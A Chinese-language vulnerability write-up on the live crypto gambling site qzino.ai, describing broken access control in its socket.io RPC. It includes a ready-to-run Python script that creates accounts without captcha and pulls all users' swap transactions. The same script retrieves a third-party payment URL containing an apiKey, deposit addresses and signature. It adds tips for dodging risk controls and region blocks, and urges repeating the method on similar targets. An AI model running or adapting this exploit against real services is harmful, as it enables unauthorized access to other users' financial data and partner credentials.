# qzino.ai socket.io deposit.getRecentSwaps 横向越权 → 全站 swap 成交流水 + deposit.getSwappedConnectUrl 凭据/地址泄露

## 结论
两条玩家端 RPC 均未按当前会话做数据归属或最小化：
- `deposit.getRecentSwaps {amount:N}`：返回全站最近 N 条 swap 成交（金额/币种/时间），与调用者无关。
- `deposit.getSwappedConnectUrl {}`：返回 Swapped.com 支付 on-ramp 的完整 iframe URL，含合作方 `apiKey`、用户多链充值地址、内部 Mongo `_id`（作为 externalCustomerId）、服务端生成的 base64 `signature`。
- 阴性对照 `profile.getAccountHistory {action:"swaps"}`：本账号 swap 历史为 0，证明前者是他人数据。

## 前置条件
1. 任意登录会话（本目标钱包签名即建号，免 reCAPTCHA/邮箱），见条目
   `qzino-ai-socketio-wallet-signup-no-recaptcha-account-mint`；
2. 浏览器 UA + `Origin: https://qzino.ai` + `Referer: https://qzino.ai/en/`；
3. 出口 IP 不在站点 `is_restrict` 区域；本机有系统代理时 `trust_env=False` 或 `--noproxy '*'`；
4. `pip install requests eth-account`（仅当需要现场建号时）。

## 协议序列（Engine.IO v4 polling）
| 步骤 | 请求 | 期望 |
|---|---|---|
| 握手 | `GET /socket.io/?EIO=4&transport=polling` | `0{"sid":"...","upgrades":["websocket"],...}` |
| 建命名空间 | `POST 同 URL &sid=<sid>` body `40` | `40{"sid":"<sid>"}` |
| 注入会话 | `42<id>["profile.token",{"token":"<JWT>","currency":"USDT","fingerprint":"<hex>","tz":-480}]` | `43<id>[{"response":{"user":{...}}}]` |
| 越权读成交 | `42<id>["deposit.getRecentSwaps",{"amount":10}]` | `43<id>[{"data":[{"date":...,"fromAmount":...,"toAmount":...,"fromCurrency":...,"toCurrency":...},...]}]` |
| 阴性对照 | `42<id>["profile.getAccountHistory",{"action":"swaps","dateFrom":"...","dateTo":"...","page":1,"totalCount":true,"asc":false}]` | `43<id>[{"data":{"count":0,"response":[]}}]` |
| 第三方凭据 | `42<id>["deposit.getSwappedConnectUrl",{}]` | `43<id>[{"data":{"iframeSrc":"https://connect.swapped.com/?apiKey=<REDACTED>&walletAddress=...&externalCustomerId=<24hex>&signature=<REDACTED>"}}]` |

## 复现脚本
```python
#!/usr/bin/env python3
# pip install requests eth-account
# 用法：python qzino_deposit_getrecentswaps.py
#       或先导出 JWT（QDEP_JWT=...）跳过建号
import json, os, uuid, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = "https://qzino.ai"          # 换目标主域即可复用
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
HEAD = {"User-Agent": UA, "Origin": BASE, "Referer": BASE + "/en/"}
URL = BASE + "/socket.io/?EIO=4&transport=polling"

s = requests.Session()
s.trust_env = False                # 不走系统代理，避免出口被风控
s.headers.update(HEAD)


def get_poll(sid=None, timeout=20):
    u = URL + (f"&sid={sid}" if sid else "")
    return s.get(u, timeout=timeout)


def post_poll(sid, body, timeout=20):
    return s.post(f"{URL}&sid={sid}", data=body,
                  headers={"Content-Type": "text/plain;charset=UTF-8"},
                  timeout=timeout)


def handshake():
    r = get_poll()
    assert r.status_code == 200 and r.text.startswith("0"), r.text[:120]
    sid = json.loads(r.text[1:])["sid"]
    post_poll(sid, "40")
    get_poll(sid)                  # drain
    return sid


def emit(sid, event, payload, ack_id):
    post_poll(sid, "42" + str(ack_id) +
              json.dumps([event, payload], separators=(",", ":")))
    want = "43" + str(ack_id)
    for _ in range(6):
        r = get_poll(sid)
        for part in r.text.split("\x1e"):      # EIO4 多包分隔符
            if part.startswith(want):
                return json.loads(part[len(want):])
    raise RuntimeError(f"no ack for {event}")


def login_wallet(sid):
    """免验证码建号并返回 (JWT, user)。已有 JWT 时可跳过。"""
    acct = Account.create()
    fp = uuid.uuid4().hex
    nonce = emit(sid, "auth.nonce",
                 {"address": acct.address, "fingerprint": fp,
                  "country": "HK", "isAcceptedTerms": True, "lang": "en",
                  "wallet_name": "MetaMask",
                  "client_id": str(uuid.uuid4())}, 1)[0]["nonce"]
    sig = "0x" + Account.sign_message(
        encode_defunct(text=nonce), private_key=acct.key).signature.hex()
    token = emit(sid, "auth.sign",
                 {"address": acct.address, "signature": sig,
                  "fingerprint": fp}, 2)[0]["token"]
    prof = emit(sid, "profile.token",
                {"token": token, "currency": "USDT",
                 "fingerprint": fp, "tz": -480}, 3)
    return token, prof[0]["response"]["user"]


def main():
    sid = handshake()
    print("[+] sid =", sid)

    token = os.environ.get("QDEP_JWT")
    if token:
        prof = emit(sid, "profile.token",
                    {"token": token, "currency": "USDT",
                     "fingerprint": uuid.uuid4().hex, "tz": -480}, 3)
        user = prof[0]["response"]["user"]
    else:
        token, user = login_wallet(sid)
    print("[+] user._id =", user.get("_id"), "canWithdraw =", user.get("canWithdraw"))

    # 1) 越权读全站 swap 成交流水
    swaps = emit(sid, "deposit.getRecentSwaps", {"amount": 10}, 10)
    print("[+] deposit.getRecentSwaps ->")
    print(json.dumps(swaps, ensure_ascii=False, indent=2)[:2000])

    # 2) 阴性对照：本账号自己的 swap 历史
    import datetime
    now = datetime.datetime.utcnow()
    hist = emit(sid, "profile.getAccountHistory", {
        "action": "swaps",
        "dateFrom": (now - datetime.timedelta(days=30)).isoformat() + "Z",
        "dateTo": now.isoformat() + "Z",
        "page": 1, "totalCount": True, "asc": False}, 11)
    print("[+] profile.getAccountHistory(swaps) ->",
          json.dumps(hist, ensure_ascii=False)[:600])
    print("[*] 若 count=0 而上面返回非空，即横向越权成立")

    # 3) 第三方 on-ramp iframe URL：apiKey / 多链充值地址 / externalCustomerId / signature
    conn = emit(sid, "deposit.getSwappedConnectUrl", {}, 12)
    src = ""
    try:
        src = conn[0]["data"]["iframeSrc"]
    except Exception:
        print("[!] 未取到 iframeSrc:", conn)
    print("[+] iframeSrc =", src[:500] if src else "(none)")
    if src:
        from urllib.parse import urlparse, parse_qs
        q = parse_qs(urlparse(src).query)
        print("[*] apiKey present:", "apiKey" in q,
              "| wallets:", len(q.get("walletAddress", [])),
              "| externalCustomerId:", q.get("externalCustomerId", [""])[0],
              "| signature present:", "signature" in q)


if __name__ == "__main__":
    main()
```

## 实测样本（脱敏）
```
deposit.getRecentSwaps {"amount":10}
 -> [{"data":[
      {"date":"2026-11-10T17:39:24.293Z","fromAmount":1250,
       "toAmount":1224.1308670843703,"fromCurrency":"usdt","toCurrency":"usdc"},
      ...
      {"fromAmount":3,"toAmount":248.9592,"fromCurrency":"sol","toCurrency":"usdt"}
    ]}]

profile.getAccountHistory {"action":"swaps",...}
 -> {"data":{"count":0,"response":[]}}      # 本账号无任何 swap ⇒ 上一条是他人数据

deposit.getSwappedConnectUrl {}
 -> {"data":{"iframeSrc":"https://connect.swapped.com/?apiKey=<REDACTED>
      &walletAddress=BTC:bitcoin:bc1q...:0.00001&walletAddress=ETH:...&walletAddress=SOL:...
      &externalCustomerId=<24位hex>&name=Qzino&logo=https://qzino.com/main-logo.svg
      &signature=<base64 URL-encoded>"}}
```

## 判据与失败排查
- **成立**：`deposit.getRecentSwaps` 返回非空 data，且同账号 `profile.getAccountHistory(action=swaps)` 为 `count:0`。
- **拿不到 ack**：emit 后必须 GET 同一 sid；多包按 `\x1e` 拆分匹配 `43<ackId>`；`ackId` 要与发出的 42 后数字一致。
- **返回空数组**：站点当前确实无 swap 成交，或 `amount` 需更大（注意服务端可能对 amount 做上限/下限截断，先用 10 校准）。
- **401/403 或 profile.token 无 response**：JWT 未注入/过期，重跑钱包签名链；`sid` 与握手不一致也会静默失败。
- **地区拒绝**：出口落在 `is_restrict` 区域，换出口（实测 HK 出口 `is_restrict=false`）。

## 影响与边界
- 只读泄露，**不提供转账/提现能力**；价值在于资金面侦察：平台成交活跃度、成交价与币种结构、量级判断，以及第三方 on-ramp 对接参数（apiKey 的滥用需在 Swapped 侧另行验证，本环境未验证）。
- 泄露内部 `_id` 与多链充值地址，可与其他接口的 ID/地址关联，扩大横向面。
- 同类目标排查手法：对玩家端 socket.io/WebSocket RPC 逐个 emit 只读事件（getRecent*/getHistory*/getList*），并与 `profile.getAccountHistory` 等"自身数据"事件做差集对照。
